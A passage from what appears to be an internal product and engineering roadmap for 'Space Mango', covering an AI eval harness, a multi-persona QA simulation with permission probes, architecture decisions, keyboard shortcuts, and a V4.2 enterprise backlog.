- **Architectural & Structural Demand:** Versioned golden dataset (`evals/`) + deterministic scorer (`scripts/run-evals.js`) running fast recorded fixtures on PR CI and live model runs nightly.
- **Technical Specification:**
  1. Author `>= 70` golden cases across the 6 suites in §7.5.E: Intent Routing (`25`), AppSpec Synthesis (`15`), Diff Evolution (`10`), Tier-B Widget Benign + Red-Team (`20`), Personal Assistant Q&A (`10`), and Voice/Banned-Jargon Scan.
  2. Build `scripts/run-evals.js` supporting `--mode=offline` (PR CI) and `--mode=live --model=<id>` (nightly / model-switch comparison), outputting a JSON scorecard (`routing_acc`, `first_pass_valid`, `median_tokens`, `redteam_block_rate`, `jargon_hits`, `cost_per_space`).
  3. Wire PR CI regression gate (fail if routing drops `> 2 pts`, red-team `< 100%`, or jargon `> 0`) and record baseline scores in §9.
- **Owned Files:** `evals/**`, `scripts/run-evals.js`, `.github/workflows/ci.yml`
- **Architectural Decision (Locked):** Pull offline evals (`--mode=offline`) into **W2a** so DeepSeek-class prompt/schema quality is measured *during* `V41-14` refactoring, and run live model comparisons (`--mode=live --model=<id>`) nightly and before any post-Phase-1 model switch (`OD-2`).
- **Hard Acceptance Criteria:**
  - [ ] `node scripts/run-evals.js --mode=offline` passes in PR CI (`< 30s`) across all `>= 70` golden cases in 6 suites.
  - [ ] Live DeepSeek-class baseline scorecard recorded in §9; meets §7.5.B & §7.5.E gates (`>= 95%` routing, `100%` typo/"yes", `>= 90%` first-pass valid, `100%` red-team reject, `>= 95%` Personal Assistant Q&A with `0` spurious builds, `0` jargon hits).

**`V41-19` — Multi-Persona Synthetic User & Team Simulation Suite (Final Product Acceptance)**
- **Wave:** W3 *(Final Acceptance Gate after `V41-04..18` & `V41-10`)* · **Priority:** P0 (Release Gate) · **Owner Role:** QA Simulation Lead + Multi-Persona Agents + Server/DB Tracer · **Dependencies:** `V41-08`, `V41-06`, `V41-04`, `V41-07`, `V41-15`, `V41-18`, `V41-16`, `V41-10` · **Closes:** End-to-End Real-User, Team Collaboration & Server Telemetry Proof
- **Product Demand:** Validates Space Mango as real humans and teams actually use it — solo life planning, friend/family sharing & remixing, small-business owner + employee collaboration, permissions, approvals, Living Docs, shortcuts, and Nebula personal assistance — surfacing real UX friction, latency bottlenecks, and multi-user bugs before public launch.
- **Architectural & Structural Demand:** Uses cleanly provisioned, isolated synthetic Supabase Auth accounts (`*@test.spacemango.local`, auto-resettable via `scripts/provision-persona-accounts.mjs`, zero pollution of real user accounts) paired with an independent background **Server & DB Telemetry Tracer** capturing full HTTP request/response logs, `ai_usage_ledger`, `v3_subagent_jobs`, `rate_limits`, `product_events`, and Supabase `postgres_logs`/`edge_logs`/`auth_logs`.
- **Technical Specification:**
  1. **Synthetic Persona Provisioner (`scripts/provision-persona-accounts.mjs`):** Uses `SUPABASE_SERVICE_ROLE_KEY` (never hardcoded) to idempotently create/reset 4 isolated test personas with clean display names and roles:
     - **Persona 1 — Maya (Solo Life & Relocation Planner):** Creates Space via typo prompt + `"yes"` confirmation, embeds live blocks via `/` in Tiptap Living Doc, toggles Living Tiles, uses `Mod+K` Quick Jump, tests cross-Space `search_my_spaces` briefing + `manage_memory` (*remember → forget*), and mints a `/s/:token` share link.
     - **Persona 2 — Arjun (Friend / Family Co-Editor):** Accepts Maya's invite / `/s/:token`, votes in public & anonymous Polls, posts emoji Cheers/reactions, executes **"Make it yours" (Remix)** verifying `0` private rows/cards copy over, and verifies **View together** Realtime sync + Pop-out card window.
     - **Persona 3 — Priya (Small Business Owner):** Creates a multi-card ops Space with a private owner-only Margin Card + shared Staff Inventory Card, configures an Approval Rule, invites **Ravi** as `member`, tests Draft → Publish → Rollback, approves/rejects Ravi's staged writes in Cross-Space Owner Inbox, and runs Code Mode Analyst + Tier-B custom widget.
     - **Persona 4 — Ravi (Team Employee / Least-Privilege Probe):** Signs in as Priya's invited `member`, logs daily `$0-LLM` rows, triggers Priya's Approval Rule, **actively probes security boundaries** (attempts direct read/write on Priya's private Margin Card, attempts `shape` layout edit, attempts restricted Living Doc embed & `widget-action` write → verifies strict `403` / server-side redaction and calm plain-English UI copy).
  2. **Background Server-Call & Database Tracer (`observer` subagent):** Captures every API call (`method`, `path`, `status`, `duration_ms`), verifies `ai_usage_ledger` (`ttft_ms`, `total_ms`, `tokens_in/out`, `model_used`), `v3_subagent_jobs`, `rate_limits`, `product_events`, and 24h Supabase `postgres_logs`/`edge_logs`/`auth_logs`.
  3. **Structured Experiment Report & Indestructible Archive:** Each persona outputs structured UX feedback (*Delights*, *Friction*, *Bugs*) + host-verified screenshots staged in `docs/assets/qa/`, consolidated into a permanent entry in `QA_VERIFICATION_LOG.md`. Any P0/P1 bug discovered triggers the mandatory `AGENTS.md` hotfix + live re-verification loop.
- **Owned Files:** `scripts/provision-persona-accounts.mjs`, `tests/personas/**`, `docs/assets/qa/**`, `QA_VERIFICATION_LOG.md`
- **Architectural Decision (Locked):** Isolate all synthetic personas under `*@test.spacemango.local` with idempotent teardown/reset (never touch real user data); separate persona UX execution from server/DB telemetry tracing so every frontend click is correlated against real Postgres + HTTP logs.
- **Hard Acceptance Criteria:**
  - [ ] All 4 dummy persona accounts provision and authenticate cleanly without affecting any non-test user data.
  - [ ] Cross-persona flows succeed end-to-end: Maya ↔ Arjun (invite, polls, reactions, `/s/:token` Remix with `0` private rows, Pop-out) and Priya ↔ Ravi (invite, Approval Rule pause → Owner Inbox approve/reject, Draft → Publish → Rollback).
  - [ ] Ravi's least-privilege security probes confirm `100%` `403` / server-side redaction on private Cards, restricted Living Doc embeds, layout `shape`, and unauthorized `widget-action` calls with `0` raw error leaks in UI.
  - [ ] Server/DB Tracer confirms `0` 5xx errors, `0` SQL `23502`/`42501` errors, populated `ai_usage_ledger` + `product_events` telemetry rows, and all persona UX feedback + screenshots archived permanently in `QA_VERIFICATION_LOG.md`.

---

#### D. North Star, Activation Funnel & Event Taxonomy
- **North Star:** **Weekly Active Spaces (WAS)** — Spaces with ≥ 3 `$0-LLM` interactions (record add/edit, doc edit, poll vote, widget action) by ≥ 1 member in a 7-day window. Rationale: measures *use of the made thing*, not chat volume, and aligns with the `$0-LLM` daily-runtime cost model.
- **Activation funnel (Day 0 → Day 7):** `prompt_submitted` → `space_build_dispatched` → `space_ready` → `first_record_added` → `returned_d1` → `returned_d7` → `share_link_created` / `remix_completed`.
- **Quality & trust events:** `build_failed`, `build_cancelled`, `diff_draft_discarded` (proxy for bad generations), `decision_confirmed` / `decision_cancelled`, `widget_rejected_by_validator`, `rate_limited_shown`, `retry_clicked`.
- **Guardrail metrics:** cost per WAS, p95 ready-tile latency, build failure rate ≤ 3 %, discard rate ≤ 15 %.

#### E. Eval Harness Design (Prompt & Model Change Safety)
| Suite | Cases | Scoring | Gate |
|---|---|---|---|
| Intent routing | 25 (typos, "yes"/"the second one", create-vs-edit while another Space is open, restricted requests) | exact tool + key args match | ≥ 95 %, typo/"yes" = 100 % |
| AppSpec synthesis | 15 diverse goals (personal, household, small business) | schema-valid first pass, block variety, no hardcoded-category leakage, token count | ≥ 90 % valid, median ≤ 900 output tokens |
| Diff evolution | 10 v1 → v2 requests | additive-only, records preserved, layout preserved | 100 % additive |
| Tier-B widget | 10 prompts + 10 red-team | validator pass on benign, reject on malicious | 100 % reject on red-team |
| Personal assistant Q&A | 10 (cross-Space briefing, doc/record lookup, memory recall/forget, connector read, coaching without spurious build) | grounded context accuracy + 0 spurious `create_space` | ≥ 95 % accurate, 0 spurious builds |
| Voice & copy | sampled replies | banned-jargon scan, ≤ 2 sentences | 0 jargon hits |

#### F. Architecture & Product Decisions
| ID | Decision Topic | Locked Decision / Status |
|---|---|---|
| **`OD-1`** | Cards, Living Docs & Chat UI architecture | **Locked (§7.5.H, §7.5.K):** Unified JSON Block Tree + Single `defineBlock` Zod Registry + Universal Tiptap `spaceEmbed` (zero external OpenUI dependency). Retire `view.openui` regex parser (`V41-14`). Chat stays in-house behind a `ChatRuntime` adapter (`V41-07`). |
| **`OD-2`** | Primary model & budget policy | **Locked (§7.5.I):** DeepSeek-class models for Phase 1 development; switch post-Phase-1 strictly via `*_MODEL_CHAIN` config + `V41-12` eval-harness comparison. |
| **`OD-3`** | Ephemeral store & Redis migration policy | **Locked (Postgres adapter now → Upstash Redis on triggers):** Route rate limits, O(1) daily AI spend (`user_daily_ai_spend`), and cross-instance `turn:stop` flags through `modules/v3/ephemeral-store.js` backed by Supabase Postgres in V4.1 (single-platform rule). Swap in an **Upstash Redis** (Vercel Marketplace) adapter only when **any** trigger fires: (1) limiter p95 > `20ms`; (2) DAU > `10k` with hot-row contention; or (3) multi-instance Fluid Compute causes `> 2%` missed `turns/:id/stop` cancellations or SSE reconnect frame drops. |
| **`OD-4`** | Vector memory (`pgvector` HNSW) timing | **Deferred:** Ship embedding writer + HNSW RRF only if `V41-09` recall eval shows text/graph retrieval < 80 %. |
| **`OD-5`** | Launch wedge segment | **Open:** Product remains domain-agnostic, but activation copy, golden evals, and starter prompts should focus on one primary wedge (households/friend groups *or* micro-businesses) for clean funnel telemetry. |
| **`OD-6`** | Grammar & block spec packaging | **Locked (§7.5.M):** Internal monorepo workspace package (`packages/space-spec` → `@space-mango/spec`, `V41-17`); publish as external npm SDK only when 3rd-party plugin authors or external runtimes require it post-V4.2. |
| **`OD-7`** | Backend runtime language (Node 22+ TS vs. Rust) | **Locked — Stay TypeScript / Node 22+ on Vercel Fluid Compute.** Space Mango's bottlenecks are LLM (`800–1500ms`) and DB I/O (`10–80ms`), not Node CPU (`<2ms`). Migrating to Rust would break shared `@space-mango/spec` Zod schemas and Vercel AI SDK (`ai`, `@ai-sdk/code-mode`) for `<1.5ms` gain. Consider surgical Rust→WASM (or Tauri desktop shell) only if profiling proves a client-side CPU bottleneck or desktop demand post-100k users. |

#### G. Execution Order & Exit Criteria
```mermaid
flowchart LR
  W0["W0: V41-00 Spec DONE"] --> W1["W1: Safety, Telemetry & Reliability (V41-01, 02, 03, 11, 13)"]
  W1 --> W2a["W2a: Platform & Evals (V41-17, 14, 08, 05, 12-offline)"]
  W2a --> W2b["W2b: Fluid UI & Assistant (V41-06, 04, 07, 15, 18, 16)"]
  W2b --> W3["W3: Browser Proof, Live Evals & Multi-Persona Sim (V41-09, 10, 12-live, 19)"]
  W3 --> Exit{"All 7.5.B budgets green + Drift Register empty?"}
  Exit -->|Yes| V42["Unlock V4.2 feature work"]
  Exit -->|No| Fix["Fix-forward on failing budget only"]
  Fix --> Exit
```
- **V4.1 is done when:** every §2.5 row is marked resolved, all CI-enforced budgets in §7.5.B pass on `main`, the Playwright V4 suite is green on a Vercel preview, and eval baselines are recorded in §9.

#### H. `OD-1` Analysis — In-House vs. `assistant-ui` / OpenUI (Scalability & Delivery to the First 10,000 Users)

**Product framing:** *Notion did this for documents; Space Mango does it for apps and agents.* People get quick, working apps and surfaces when they ask for them, and those apps keep running every day without the LLM. Notion's lasting advantage is its **block data model**, not its editor library. For us the equivalent is the **`AppSpec` block registry** (persistent, versioned, data-bound, permissioned, remixable). Each UI choice below is judged on whether it strengthens or dilutes that model.

| Dimension | **A. In-House** (`NebulaMessageBlocks` + `BlockRenderer` + `AppSpec`) — current | **B. `assistant-ui`** (chat layer only) | **C. OpenUI** (Card/surface layer) |
|---|---|---|---|
| **What it actually solves** | Persistent data-bound app blocks + typed chat decision cards + Tier-B bridge, all on one schema. | Chat primitives: thread, composer, auto-scroll, markdown, attachments, edit/branch, keyboard a11y, tool-call UI slots. | A compact language for LLMs to stream UI that is generated fresh for each response. |
| **Fit with our moat** | ✅ *Is* the moat. Schema, renderer and diff engine share one type union. | ➖ Neutral: chat is not the moat; tool-call UI slots can host our cards. | ❌ Conflicts: Spaces must be stored, versioned, diffed (`AppSpecDiff`), permissioned and remixed, and OpenUI output isn't designed for that. Adds a **second UI representation** → drift. |
| **Delivery speed to 10k users** | ✅ Already live; zero migration. Cost = finish decomposition (`V41-06/07`). | ➖ ~1–2 weeks to adapt our resumable SSE (`turn_state`, `message_block`, `resync_required`, `clientId`) through its external-store runtime; restyle for zero-chrome. | ❌ Weeks of re-plumbing Builder prompts, renderer and validation, plus re-running all evals; no user-visible gain. |
| **Scalability (traffic)** | Neutral; UI libs don't limit scale. Scale limits at 10k are LLM cost/latency, rate limits, bundle size, DB pooling. | Neutral. | Neutral. Claimed token savings matter only if UI tokens dominate cost, and `AppSpec` diffs are already ~80–150 tokens. |
| **Scalability (team/codebase)** | ⚠️ Only if modularised: block-per-folder registry + `ChatRuntime` interface. Today's 4k-line files are the real risk. | ✅ Offloads chat edge cases (scroll anchoring, IME, a11y) to a maintained library. | ⚠️ Young dependency in the most critical path; API churn risk. |
| **Control of brand/UX** (zero-chrome, calm copy, no jargon) | ✅ Total. | ⚠️ Headless primitives allow it, but theme overrides are needed. | ⚠️ Rendering owned by library components. |
| **Lock-in / reversibility** | Owned code. | Medium: isolated behind an adapter, so it's reversible. | High: it becomes the output format of the Builder. |

**Locked UI Architecture (`OD-1`):**
1. **Cards & Surfaces → In-house `AppSpec` Block Registry (`@space-mango/spec` + `BlockRenderer`)** is canonical and permanent (`V41-06`, `V41-14`, `V41-17`).
2. **Chat → In-house `NebulaMessageBlocks` behind a `ChatRuntime` adapter** (`send`, `stop`, `retry`, `decide`, `subscribe`, `V41-07`). Re-evaluate `assistant-ui` only if ≥ 3 queued chat-polish tickets (attachments, edit/branch, a11y) would each exceed a 1–2 week migration.
3. **OpenUI (`@openuidev/*`) → Not adopted.** Space Mango adopts its 3 best patterns (single Zod registry, composable layout containers, progressive rendering) natively on `AppSpec` JSON (§7.5.K) with zero external generative-UI dependency.

#### I. Model Strategy — DeepSeek-Class for Phase 1, Measured Switch After (`OD-2`)

| Concern | Implication with DeepSeek-class (open-weight, low-cost, coding-strong) models | Required Guardrail |
|---|---|---|
| **Cost** | Very low per-token cost makes the ≤ \$0.01/Space target realistic even with a repair pass. | Still enforce `RATE_LIMIT_*` + `DAILY_AI_BUDGET_MICROCENTS` (`V41-03`): cheap ≠ unbounded. |
| **Latency** | Non-reasoning chat variants fit Nebula's ≤ 1.5 s TTFT; reasoning ("thinking") variants add multi-second delays before the first token. | Nebula = non-thinking variant; reasoning variant allowed only inside async Builder/Analyst jobs where the user isn't waiting. |
| **Tool-calling & strict JSON** | Generally capable, but less consistent than frontier models on large nested schemas and 11-tool selection. | Keep `AppSpec` validation + one bounded repair pass; trim tool descriptions; keep the deterministic multi-turn fallback in `nebula-tools.js`; track first-pass validity in evals. |
| **Data residency & privacy** | The first-party DeepSeek API is hosted in China; OpenRouter can route the same weights to other hosts. | Use OpenRouter provider routing to pin non-China hosts with zero-data-retention policies; document chosen providers in §8. |
| **Switching later** | Switching models silently changes routing, AppSpec quality and voice. | Switch only through `*_MODEL_CHAIN` config + eval-harness comparison (`V41-12`); log `model_used` per call (`V41-05`). No provider-specific SDK features in core code. |

#### J. Can Code Mode Take Us Further? — Yes, as the **"Agents" half** of "Apps & Agents"

Code Mode lets the model write a short JS program that calls our host tools inside a sandbox, instead of making many separate tool calls. It suits DeepSeek-class models because they are strong at writing code. Recommended expansions, in priority order:

| # | Use | What changes | Product value | Phase |
|---|---|---|---|---|
| **1** | **Batch multi-step Nebula requests** ("log these 6 items, chart spend, pin it") | One sandboxed script calls `upsert_records` ×6 + `query_records` + `manage_desk` instead of 8 LLM↔tool round-trips (`stepCountIs(5)` would truncate today). | Fewer LLM calls, lower latency, works around weaker multi-step tool selection. Writes still pass Approval AST. | V4.2 |
| **2** | **Saved Automations ("Space Agents")** stored in `AppSpec.automations[]` | Builder writes a small script **once**; it then runs on triggers (`record.created`, schedule, threshold) deterministically in the sandbox with **`$0 LLM` per run**. E.g. "when stock < 5, add to shopping list", "every Monday summarise last week". | Turns apps into agents without per-run LLM cost, the strongest Notion-beyond differentiator. Versioned, diffable, remixable like any block. | V4.2–V4.3 (needs `V41-13` first) |
| **3** | **Formula / computed fields** | Field type `formula` whose expression compiles to a sandboxed pure function (no tools). | Notion-style power users; runs client- or server-side at `$0 LLM`. | V4.2 |
| **4** | **Import & transform** (CSV/paste/connector → entities) | Model writes a mapping script once; script processes all rows. | Fast onboarding of existing spreadsheets, a major activation lever for the first 10k. | V4.2 |
| **5** | **Cross-Space / connector joins** | Already in scope for the Analyst. | — | Existing |

**Guardrails before expanding Code Mode:** `V41-13` (no unsandboxed fallback; CPU/memory/tool-call caps); scripts persisted with `AppSpec` revisions and statically validated; all writes through host tools → Approval AST → RLS; per-automation run quota + kill switch flag (`ENABLE_SPACE_AUTOMATIONS=false` until evals pass); never used for UI rendering (UI stays declarative Tier-A/Tier-B).

#### K. Unified Block Tree & Notion-Like Living Doc Integration (`V41-14`, `V41-15`)

Space Mango unifies Cards, Living Docs, and Chat pins on **one JSON Block Tree** defined by a single Zod registry (`defineBlock` in `@space-mango/spec`) — delivering composable dashboards, progressive streaming (`streamObject`), and universal Living Doc embeds without an external UI DSL.

##### 1. Four-Category Unified Block Model (`packages/space-spec/src/block-registry.ts`)
```
BlockRegistry (single Zod source of truth -> TS types, validator, Builder prompt, Tiptap '/' menu, README)
 ├── 1. Layout Containers (children[], max depth 3): stack, columns, section
 ├── 2. Prose & Docs: living-doc (docId -> Tiptap space_docs), callout, rich-text, divider
 ├── 3. Live Data & Action Blocks (AppSpec ID refs only): table, kanban, calendar, gallery,
 │      timeline, chart, metric-row, form, quick-log, checklist, progress-bar,
 │      streak-badge, filter-bar, poll, card-link, button-row, reaction-bar
 └── 4. Escape Hatch: custom-widget (Tier-B sandboxed iframe)
```

**One `<BlockNode />` renders identically across all 3 surfaces (zero shims):**
1. **Card Views:** Nested `columns([living-doc, table])` or `stack([metric-row, columns([chart, kanban])])` — mixed prose + live apps in one layout.
2. **Living Docs (`/` slash menu):** Tiptap `SpaceEmbedNode` stores `{ block: SpaceBlock }` (IDs only, never inline row data) and renders via `<BlockNode />`. Every block with `embeddableInDoc: true` auto-populates the `/` menu and is enforced server-side by `redactRestrictedDocEmbeds()`.
3. **Nebula Chat:** Analyst/tool responses emit `SpaceBlock[]` so **Pin to Card** and **Insert into Doc** copy the exact validated block JSON verbatim.

##### 2. Why Unified JSON Block Tree Beats an External Layout DSL
- **Single format everywhere:** Cards, Tiptap `spaceEmbed`, Chat pins, drag-and-drop reordering, and `AppSpecDiff` (`insert_block`, `update_block`, `move_block`, `remove_block`) all operate on one JSON tree with zero translation bridges or text-DSL round-trip serialization.
- **Highest reliability on DeepSeek-class models:** Native JSON structured output (`streamObject` + Zod) avoids niche DSL syntax hallucinations.
- **Zero dependency & bundle overhead:** Deletes the 218-line `OpenUiViewRenderer.tsx` regex parser and the 6-item `case "space-embed"` shim (`0` new runtime deps).

#### L. Keyboard Shortcuts & `$0-LLM` Quick Command System (`V41-16`) `[V4.1 BUILD TARGET]`

To deliver Notion-grade speed while preserving Space Mango's zero-chrome floating aesthetic, all keyboard shortcuts live in **one declarative registry** (`desk/shortcuts.ts`) powering the listener hook (`useKeyboardShortcuts`), the `Mod+K` Quick Command Palette, and the `Mod+/` (`?`) calm cheat sheet — so bindings and docs never drift.

| Shortcut (`Mod` = `⌘` macOS / `Ctrl` Win·Linux) | Action (Plain-English UI Label) | Scope & Guardrails |
|---|---|---|
| `Mod + K` | **Quick Jump** (switch Space, open/hide Card, jump to Home Pin, `+ Add Card`) | Works globally; 100% deterministic `$0-LLM` fuzzy filter over caller-authorized Spaces/Cards. |
| `Mod + J` | **Open / close Chat** (focuses Nebula input) | Works globally; preserves current Space & `Viewing:` context. |
| `Mod + Shift + N` | **Add Card** (Note, Tracker, or Checklist in current Space) | `$0-LLM` immediate creation; disabled for `viewer` role. |
| `Mod + 1` … `Mod + 9` | **Jump to Card / Home Pin 1–9** | Focuses open Card `1..N` (or expands minimized Living Tile). |
| `Mod + [` / `Mod + ]` | **Previous / Next tab** inside active Card | Cycles Card views cleanly without touching browser history. |
| `Mod + Shift + M` | **Hide / Open** (minimize active Card to Living Tile or restore) | Syncs `user_desk_state` deterministically. |
| `Mod + Shift + F` | **Focus mode** (toggle fullscreen on active Card) | Works on Desk & Pop-out. |
| `Mod + Shift + S` | **Share** (open Share popover) | Respects role ACLs. |
| `Mod + /` *(or `?` outside inputs)* | **Keyboard shortcuts** (calm cheat sheet modal) | Auto-generated from `shortcuts.ts` registry. |
| `Escape` | **Close top layer** | Deterministic stack order: Confirmation Modal → Command Palette / Shortcut Sheet → Row Detail Drawer → Popovers → Chat Drawer. |

**Safety & Accessibility Rules:**
1. **Input & Editor Guard:** Non-modifier keys (`?`) are ignored whenever focus is inside `<input>`, `<textarea>`, `<select>`, `[contenteditable="true"]` (Tiptap Living Docs), or a focused Tier-B `CustomWidgetFrame` iframe.
2. **Never Hijack Browser/Editor Essentials:** Never bind `Mod+C/V/X/Z/Y/A/F/R/W/T/B/I/U`.
3. **Zero Internal Jargon:** All palette items and cheat-sheet labels strictly obey Section 1.2 vocabulary (`Space`, `Card`, `Nebula`, `Chat`, `Open / Hide`, `Share`, `View together`).

#### M. Grammar & Block Spec Packaging Strategy (`OD-6`) — Internal Package Now, Public SDK on Trigger

**Current state:** `src/v3/space-document.ts` is bundled as `./v3` inside the legacy `zero-dom-virtual-layout` root package, while `apps/space-mango-web` hand-duplicates 799 lines of types in `src/features/v3-desk/types.ts` (drift risk).

| Option | Delivery Speed (0 → 10k users) | Modularity & Drift Prevention | Verdict |
|---|---|---|---|
| **1. Separate Git repo + published npm SDK today** | ❌ Slow — every block/field tweak needs version bump, npm publish, lockfile sync across 2 apps. | ✅ Clean boundary, but premature without 3rd-party consumers. | **Do NOT do in V4.1.** |
| **2. Keep inside legacy root (`src/v3/`) + copy types in web** | ✅ Fast short-term. | ❌ Frontend `types.ts` keeps drifting from backend `space-document.ts`; coupled to legacy Canvas package. | **Retire in `V41-14`.** |
| **3. Internal monorepo workspace package (`packages/space-spec` → `@space-mango/spec`)** | ✅ **Instant** — live TypeScript/ESM imports across `fluid-workspace` & `space-mango-web`, zero publish overhead. | ✅ **100% extractable** — pure ESM + `zod` only (0 DB/React/network deps); deletes duplicated `types.ts`; ready to `npm publish` in 1 command later. | **Locked (`V41-17`).** |

**What belongs inside `@space-mango/spec` (`packages/space-spec/`):**
- `defineBlock` Zod registry (`block-registry.ts`), `SpaceDocument` / `AppSpec` schema, `AppSpecDiff` additive patcher, Approval Predicate AST, Remix sanitizer, `redactRestrictedDocEmbeds`, and prompt-schema/README generators.
- **Strictly excluded:** React components, Postgres/Supabase queries, HTTP routers, and LLM SDK calls.

**Trigger to publish externally as a standalone SDK:** Only when (a) 3rd-party developers/enterprises author custom blocks or validate `AppSpec` outside this repo, OR (b) an external runtime (mobile native app, CLI, Electron shell) consumes it from another repo, AND the block schema has stabilized past V4.2.

#### N. Enterprise Readiness Gap Audit & Agent-Load Scaling Strategy (V4.1 → V4.2 Path)

##### 1. Honest Enterprise Readiness Audit (`AppSpec v4.0` Today vs. Complex Business Apps)
Current `AppSpec v4.0` already covers **~80% of operational & team apps** (CRM trackers, inventory, project ops, approvals, client portals, Living Docs) at `$0-LLM` daily runtime. Five specific primitives unlock the remaining **~20% of complex/enterprise apps** cleanly in V4.2 (without changing our core architecture):

| # | Enterprise Capability | Status Today (`v4.0`) | V4.2 Unlock (Additive to `@space-mango/spec`) |
|---|---|---|---|
| **1** | **Relational Data (`relation`, `rollup`, `formula`)** | ❌ Missing — 13 scalar field types only (flat tables). | Add `relation` (`targetEntityId`, `cardinality`), `rollup`, and sandboxed `$0-LLM` `formula` fields (§7.5.J #3). Unlocks *Customers → Orders → Line Items*, *Projects → Tasks → Time Logs*. |
| **2** | **Row-Level & Field-Level Permissions** | ⚠️ Card-level RBAC only (`card_permissions`). | Add declarative `rowScope` predicates (e.g. `created_by == actor` or `branch_id == actor.branch`) and `hiddenFieldIds` per role — enforced in Postgres RLS + API projection. |
| **3** | **Stateful Event Workflows ("Space Agents")** | ⚠️ Single-step `approvalRules` + manual `aiTasks`. | Add `AppSpec.automations[]` (trigger → deterministic Code Mode script → host tool + Approval AST, `$0-LLM` per run; §7.5.J #2). |
| **4** | **Multi-Entity Group-By & Date-Bucket Queries** | ⚠️ Single-entity aggregates only (`SpaceQueryDefinition`); joins fall back to Analyst. | Extend declarative `SpaceQueryDefinition` with `groupByFieldId`, `dateBucket`, and `joinEntityId` so complex dashboards stay `$0-LLM`. |
| **5** | **Enterprise Governance (SSO/SAML, Audit Export, Staging→Prod)** | ⚠️ Supabase Auth + `audit_logs` + Draft→Publish exist; no SAML/export UI yet. | Deferred until paid enterprise contracts trigger them; current schema already supports tenant isolation cleanly. |

##### 2. Keeping Agent Load "Notion-Doc Simple" Even on Complex Apps
- **Simple Spaces (1–2 entities, ~80% of builds):** **1-shot build** (~400–700 tokens, `<5s`) — literally as lightweight for the LLM as writing a Notion page with `/table`, `/kanban`, `/chart`, `/doc`. Follow-up edits via `AppSpecDiff` emit only **~80–150 tokens**, and daily app usage is **`0` LLM tokens**.
- **Complex / Multi-Entity Enterprise Apps (3+ linked entities + rules + automations):** Never ask a single DeepSeek-class LLM call to emit a 4,000-token monolithic JSON spec (error rates spike when tracking dozens of cross-referenced IDs at once). Use a **2-Pass Layered Build** over the exact same `AppSpecDiff` engine:
  1. **Pass 1 — Scaffold (~300 tokens, `<2s`):** Emit `entities` + `relations` + empty `cards[]` shells → paints immediately on the Desk.
  2. **Pass 2 — Hydrate (~300–500 tokens per Card, parallel async jobs):** Populate each Card's views (from the `defineBlock` registry), `queries`, `approvalRules`, and `automations[]` against locked Pass-1 IDs.
- **Result:** Every individual LLM call stays small (~300–600 tokens) and schema-validated, keeping DeepSeek-class models fast and >95% reliable from a 1-card personal tracker up to a 10-card enterprise ops suite.

### 7.6 Space Mango V4.2 — Enterprise & Agentic Scale Backlog `[V4.2 BUILD TARGET — Gated on V4.1 Exit]`

> **Gate:** V4.2 starts only after V4.1 budgets (§7.5.B) and `V41-13` (Code Mode sandbox fail-closed) are green on `main`. Every ticket below is strictly additive to `@space-mango/spec` and preserves `$0-LLM` daily runtime.

| Ticket | Wave | Scope | Owned Files (indicative) | Hard Acceptance Gate | Unlocks |
|---|---|---|---|---|---|
| **`V42-01`** | W1 | **Relational Data (`relation`, `rollup`, `$0-LLM` `formula` fields)**: extend `@space-mango/spec` `SpaceFieldType` with `relation` (`targetEntityId`, `cardinality: 'one' \| 'many'`, `displayFieldId`), `rollup` (`relationFieldId`, `targetFieldId`, `aggregate`), and `formula` (pure sandboxed expression, no tools); add lookup/rollup resolution in dual store + relation picker & read-only formula/rollup renderers in `RowDetailDrawer` & `BlockRenderer`. | `packages/space-spec/**`, `modules/v3/store/**`, `apps/space-mango-web/src/features/v3-desk/{RowDetailDrawer.tsx,blocks/**}` | Linked *Customers → Orders → Line Items* Space creates, edits, rolls up totals, and computes formulas deterministically with 0 LLM calls; Remix remaps relation IDs cleanly. | §7.5.N #1, §7.5.J #3 |
| **`V42-02`** | W1 | **Row-Level (`rowScope`) & Field-Level (`hiddenFieldIds`) Permissions**: extend `card_permissions` / entity security rules with declarative `rowScope` predicates (`created_by == actor`, `field == actor.attribute`) and per-role `hiddenFieldIds`; enforce in Postgres RLS + API read/write projection + CSV/Analyst/Widget responses + Share UI. | `packages/space-spec/**`, `supabase/migrations/202612__v42_row_field_acl.sql`, `modules/v3/{store/**,router.js}`, `ShareSheet.tsx` | Staff member cannot read or infer hidden fields (e.g. `cost_price`) or out-of-scope rows via REST, Living Doc embeds, Code Mode Analyst, or Tier-B widgets (verified by security test). | §7.5.N #2 |
| **`V42-03`** | W1 | **Multi-Entity Group-By & Date-Bucket Declarative Queries**: extend `SpaceQueryDefinition` with `groupByFieldId`, `dateBucket` (`day`/`week`/`month`), and `joinEntityId` (via `relation` field) executed deterministically in Postgres + in-memory store for Charts, MetricRows, and Tables. | `packages/space-spec/**`, `modules/v3/store/**`, `blocks/chart/**` | Weekly spend by category & joined order-totals charts render `<100ms` at `$0-LLM` without invoking Code Mode Analyst. | §7.5.N #4 |
| **`V42-04`** | W2 | **2-Pass Layered Builder (`Scaffold → Hydrate`) for Complex Spaces**: detect multi-entity / complex goals (`>= 3` entities or relations/automations) in `builder.js` and run Pass 1 (`Scaffold`: entities + relations + Card shells, ~300 tokens, immediate Desk paint) followed by parallel Pass 2 (`Hydrate`: per-Card views, queries, rules, automations via `AppSpecDiff`, ~300–500 tokens each). | `apps/fluid-workspace/modules/v3/{builder.js,subagent-runtime.js}`, `evals/complex-apps/**` | 10-card / 4-entity enterprise prompt passes first-try validation ≥ 90% on DeepSeek-class model with every LLM call ≤ 700 output tokens and `<2s` first paint. | §7.5.N §2 |
| **`V42-05`** | W2 | **Code Mode Saved Automations (`AppSpec.automations[]` — "Space Agents")**: add `automations[]` schema (`trigger: record.created \| record.updated \| schedule \| threshold`, bounded QuickJS script, `enabled`, `maxRunsPerDay`), static validator, event dispatcher in `modules/v3/automations.js`, per-run quota & kill switch (`ENABLE_SPACE_AUTOMATIONS`), and Approval AST routing for sensitive writes. | `packages/space-spec/**`, `modules/v3/{automations.js,codemode.js,store/**}`, `supabase/migrations/202612__v42_automations.sql` | *"When stock < 5, add to shopping list"* executes deterministically at `$0-LLM` per trigger; infinite trigger loops halted (`maxDepth: 2`); escape/quota tests 100% green. | §7.5.N #3, §7.5.J #2 |
